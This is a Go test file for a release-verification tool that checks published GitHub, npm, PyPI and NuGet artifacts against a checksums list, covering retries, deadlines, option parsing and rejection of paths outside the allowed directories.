	expect(t, "a directory", r.verify(t, only+"bundles"), "release a directory.mcpb: reading a file: ")
	if err := os.Remove(path); err != nil {
		t.Fatal(err)
	}
	// A name is one segment of the address, whatever it has.
	writeTestFile(t, path, []byte("x"))
	expect(t, "a name to escape", r.verify(t, only+"bundles"), "release a directory.mcpb: "+onGitHub+"a%20directory.mcpb: HTTP 404", "a directory.mcpb (")
}

// TestVerifyPublished_NotServedYet_WaitedFor has registries that finish while
// the run waits, on the clock of a bubble.
func TestVerifyPublished_NotServedYet_WaitedFor(t *testing.T) {
	const patient = "--retry-budget 60 --retry-delay 10 --nuget-deadline 40 "
	for _, c := range []struct {
		name, address string
		incomplete    string // what the address serves first; "" for not found
		after         int    // the attempts that fail
		want          []string
		says          []string
	}{
		{"an asset, in time", onGitHub + noticesName, "", 6, nil, []string{
			"  .. " + onGitHub + noticesName + ": HTTP 404; retrying (attempt 2)\n", "HTTP 404; retrying (attempt 7)\n", "\n53 checks passed",
		}},
		{"an asset, too late", onGitHub + noticesName, "", 8, []string{"HTTP 404 (still failing after 7 attempt(s))"}, []string{
			"Waits: 6 for GitHub, npm and PyPI; 0 for NuGet (2640s were left before the hard deadline)",
		}},
		{"the index, in time", nugetIndex, `{"versions": []}`, 4, nil, []string{
			"  .. nuget jmrplens-arcane-mcp: 1.2.3 not listed yet; retrying (attempt 2)\n", "not listed yet; retrying (attempt 5)\n", "lists 1.2.3",
		}},
		{"the index, too late", nugetIndex, `{"versions": []}`, 6, []string{"nuget jmrplens-arcane-mcp: 1.2.3 is not listed (after 5 attempt(s))"}, []string{
			"Waits: 0 for GitHub, npm and PyPI; 4 for NuGet (2660s were left before the hard deadline)",
		}},
	} {
		t.Run(c.name, func(t *testing.T) {
			r := newPublishedRelease(t)
			r.late = map[string]lateAnswer{c.address: {c.after, r.answers[c.address]}}
			if r.answers[c.address] = []byte(c.incomplete); c.incomplete == "" {
				delete(r.answers, c.address)
			}
			synctest.Test(t, func(t *testing.T) { expect(t, c.name, r.verify(t, patient), c.want...) })
			r.says(t, c.name, c.says...)
		})
	}
}

// TestVerifyPublished_Allowances_FromTheStart: what is waited for one file is
// no longer there for the next, and NuGet has its own time.
func TestVerifyPublished_Allowances_FromTheStart(t *testing.T) {
	r := newPublishedRelease(t)
	delete(r.answers, onGitHub+noticesName)
	delete(r.answers, onPyPI)
	delete(r.answers, nugetPointer)
	synctest.Test(t, func(t *testing.T) {
		start := time.Now()
		got := r.verify(t, "--retry-budget 30 --retry-delay 10 --nuget-deadline 50 --hard-deadline 100")
		expect(t, "three files", got, noticesName+": HTTP 404 (still failing after 4 attempt(s))",
			"json: HTTP 404 (still failing after 1 attempt(s))", ".nupkg: HTTP 404 (still failing after 3 attempt(s))")
		if took := time.Since(start); took != 50*time.Second {
			t.Errorf("it took %s", took)
		}
	})
	r.says(t, "three files", "Waits: 3 for GitHub, npm and PyPI; 2 for NuGet (50s were left before the hard deadline)")
	// Without a budget nothing waits, NuGet neither.
	synctest.Test(t, func(t *testing.T) {
		start := time.Now()
		if got := r.verify(t, "--retry-budget 0 --nuget-deadline 50"); len(got) != 3 || time.Since(start) != 0 {
			t.Errorf("problems %q after %s", got, time.Since(start))
		}
	})
}

// TestVerifyPublished_HardDeadline_EndsTheRun: after it no request is made,
// and what is left of the run fails at once.
func TestVerifyPublished_HardDeadline_EndsTheRun(t *testing.T) {
	r := newPublishedRelease(t)
	r.delay = 20 * time.Second
	synctest.Test(t, func(t *testing.T) {
		start := time.Now()
		got := r.verify(t, "--hard-deadline 50 --skip-npm --skip-pypi --skip-nuget")
		if len(got) != 6 || len(r.requested) != 3 { // 7 assets and the provenance, of which two came in time
			t.Errorf("%d requests, problems %q", len(r.requested), got)
		}
		for _, problem := range got {
			if !strings.HasSuffix(problem, ": the run's hard deadline passed (still failing after 1 attempt(s))") {
				t.Error(problem)
			}
		}
		if took := time.Since(start); took != 50*time.Second {
			t.Errorf("it took %s", took)
		}
	})
	r.says(t, "over", "Waits: 0 for GitHub, npm and PyPI; 0 for NuGet (0s were left before the hard deadline)")
}

func TestReadVerifyOptions_CommandLine(t *testing.T) {
	c, _, _ := newTestCall(t)
	in := func(name string) string { return filepath.Join(c.working, filepath.FromSlash(name)) }
	for args, want := range map[string]verifyOptions{
		"1.2.3 checksums.txt": {
			version: "1.2.3", checksums: in(checksumsName), release: strings.TrimSuffix(onGitHub, "/"), npm: "https://registry.npmjs.org",
			pypi: "https://pypi.org/pypi", integrity: "https://pypi.org/integrity", nuget: "https://api.nuget.org/v3-flatcontainer",
			retryBudget: 15 * time.Minute, retryDelay: 20 * time.Second, nugetDeadline: 40 * time.Minute, hard: 45 * time.Minute,
		},
		"--retry-budget 86400 --retry-delay 0.5 1.2.3 a/b --release-url http://r/ --npm-url http://n/x// --pypi-url http://p --pypi-integrity-url http://i/ " +
			"--nuget-url http://g/ --npm-sha256 n --wheels-sha256 w --packages-sha256 p --mcpb-dir m --nuget-deadline 7 --hard-deadline 0": {
			version: "1.2.3", checksums: in("a/b"), release: "http://r", npm: "http://n/x", pypi: "http://p", integrity: "http://i", nuget: "http://g",
			tarballs: in("n"), wheels: in("w"), packages: in("p"), bundles: in("m"),
			retryBudget: 24 * time.Hour, retryDelay: time.Second / 2, nugetDeadline: 7 * time.Second,
		},
	} {
		got, err := c.readVerifyOptions(strings.Fields(args))
		got.skip = nil // for TestVerifyPublished_Skipped_NotAsked
		if err != nil || !reflect.DeepEqual(got, want) {
			t.Errorf("%q: %v and\n%+v\nwant\n%+v", args, err, got, want)
		}
	}
	// PyPI by its address is PyPI, whatever the form.
	for address, want := range map[string]string{
		"https://pypi.org/pypi":       "https://pypi.org/integrity",
		"https://pypi.org/pypi//":     "https://pypi.org/integrity",
		"https://PyPI.org:443/pypi":   "https://pypi.org/integrity",
		"https://test.pypi.org/pypi":  "",
		"https://pypi.org.test/pypi":  "",
		"http://127.0.0.1:8080/pypi/": "",
		"https://pypi.org:port/pypi":  "", // not an address
	} {
		got, err := c.readVerifyOptions([]string{"1.2.3", checksumsName, "--pypi-url", address})
		if err != nil || got.pypi != strings.TrimRight(address, "/") || got.integrity != want {
			t.Errorf("--pypi-url %s: PyPI %q, its statements %q, want %q (%v)", address, got.pypi, got.integrity, want, err)
		}
	}
	for args, want := range map[string]string{
		"1.2.3":                             "1 arguments that are not options, want 2",
		"v1.2.3 x":                          `the version must be X.Y.Z, got "v1.2.3"`,
		"1.2 x":                             "the version must be X.Y.Z",
		"1.2.3 x --upload":                  "flag provided but not defined: -upload",
		"1.2.3 x --npm-sha256 ../../a":      "is outside the directories it may use",
		"--wheels-sha256 ../../a 1.2.3 x":   "is outside the directories it may use",
		"--packages-sha256 ../../a 1.2.3 x": "is outside the directories it may use",
		"1.2.3 x --mcpb-dir ../../a":        "is outside the directories it may use",
		"1.2.3 x --retry-budget -1":         "want seconds, from 0 to 86400",
		"1.2.3 x --retry-delay 86400.5":     "want seconds, from 0 to 86400",
		"1.2.3 x --nuget-deadline NaN":      "want seconds, from 0 to 86400",
		"1.2.3 x --hard-deadline forty":     "want seconds, from 0 to 86400",
		"1.2.3 ../../checksums.txt":         "is outside the directories it may use",
	} {
		_, err := c.readVerifyOptions(strings.Fields(args))
		if _, misused := errors.AsType[usageError](err); !misused || !strings.Contains(err.Error(), want) {
			t.Errorf("%q: %v, want the usage error %s", args, err, want)
		}
	}
}

// TestVerifyPublished_Digests_ReadBeforeAnyRequest: a list that cannot be read
// or lacks a file ends the run before it asks for anything.
func TestVerifyPublished_Digests_ReadBeforeAnyRequest(t *testing.T) {
	r := newPublishedRelease(t)
	sums, err := os.ReadFile(filepath.Join(r.working, checksumsName))
	if err != nil {
		t.Fatal(err)
	}
	line := func(name string) string { return digestOf(r.answers[onGitHub+name]) + "  " + name + "\n" }
	for _, c := range []struct{ name, sums, args, want string }{
		{"no notices", strings.Replace(string(sums), line(noticesName), "", 1), "", `checksums.txt lacks ["THIRD_PARTY_NOTICES"]`},
		{"no binary", strings.Replace(string(sums), line("arcane-mcp-linux-arm64"), "", 1), "", `checksums.txt lacks ["arcane-mcp-linux-arm64"]`},
		{"an empty line", "\n" + string(sums), "", `checksums.txt:1: "" is not a SHA-256, two spaces and a file name`},
		{"a note", string(sums) + "# a note\n", "", `checksums.txt:8: "# a note" is not`},
		{"binary mode", strings.Replace(string(sums), "  ", " *", 1), "", "checksums.txt:1: "},
		{"uppercase", strings.ToUpper(string(sums)), "", "checksums.txt:1: "},
		{"a path", string(sums) + strings.Repeat("a", 64) + "  ../secret\n", "", "checksums.txt:8: "},
		{"no digests of npm", string(sums), "--npm-sha256 none", "none"},
		{"empty digests of the wheels", string(sums), "--wheels-sha256 empty", `empty:1: "" is not`},
		{"other digests of the packages", string(sums), "--packages-sha256 bundles/arcane-mcp.mcpb", `arcane-mcp.mcpb:1: "bundle" is not`},
	} {
		writeTestFile(t, filepath.Join(r.working, checksumsName), []byte(c.sums))
		writeTestFile(t, filepath.Join(r.working, "empty"), nil)
		o, optionsErr := r.readVerifyOptions(append([]string{"1.2.3", checksumsName}, strings.Fields(c.args)...))
		if optionsErr != nil {
			t.Fatal(optionsErr)
		}
		if err = r.verifyPublished(t.Context(), o, r); err == nil || !strings.Contains(err.Error(), c.want) || len(r.requested) != 0 {
			t.Errorf("%s: %v after %d requests, want %s", c.name, err, len(r.requested), c.want)
		}
	}
}

// TestRunVerifyPublished_RealServer runs the subcommand over the network, to a
// server on this machine.
func TestRunVerifyPublished_RealServer(t *testing.T) {
	r := newPublishedRelease(t)
	var asked atomic.Int64
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		asked.Add(1)
		data, found := r.answers[onGitHub+strings.TrimPrefix(req.URL.Path, "/release/")]
		if !found {
			http.NotFound(w, req)
			return
		}
		_, _ = w.Write(data)
	}))
	defer server.Close()
	args := []string{"1.2.3", checksumsName, "--release-url", server.URL + "/release", "--skip-npm", "--skip-pypi", "--skip-nuget"}
	if err := runVerifyPublished(t.Context(), r.call, args); err != nil || asked.Load() != 8 {
		t.Errorf("%v after %d requests", err, asked.Load())
	}
	r.says(t, "served", "\n8 checks passed")
	if err := runVerifyPublished(t.Context(), r.call, append(args, "--hard-deadline", "0")); err == nil ||
		!strings.Contains(err.Error(), "the run's hard deadline passed (still failing after 1 attempt(s))") || asked.Load() != 8 {
		t.Errorf("%v after %d requests, none may be made after the deadline", err, asked.Load())
	}
	if err := runVerifyPublished(t.Context(), r.call, args[:1]); err == nil {
		t.Error("it ran without a checksums.txt")
	}
}
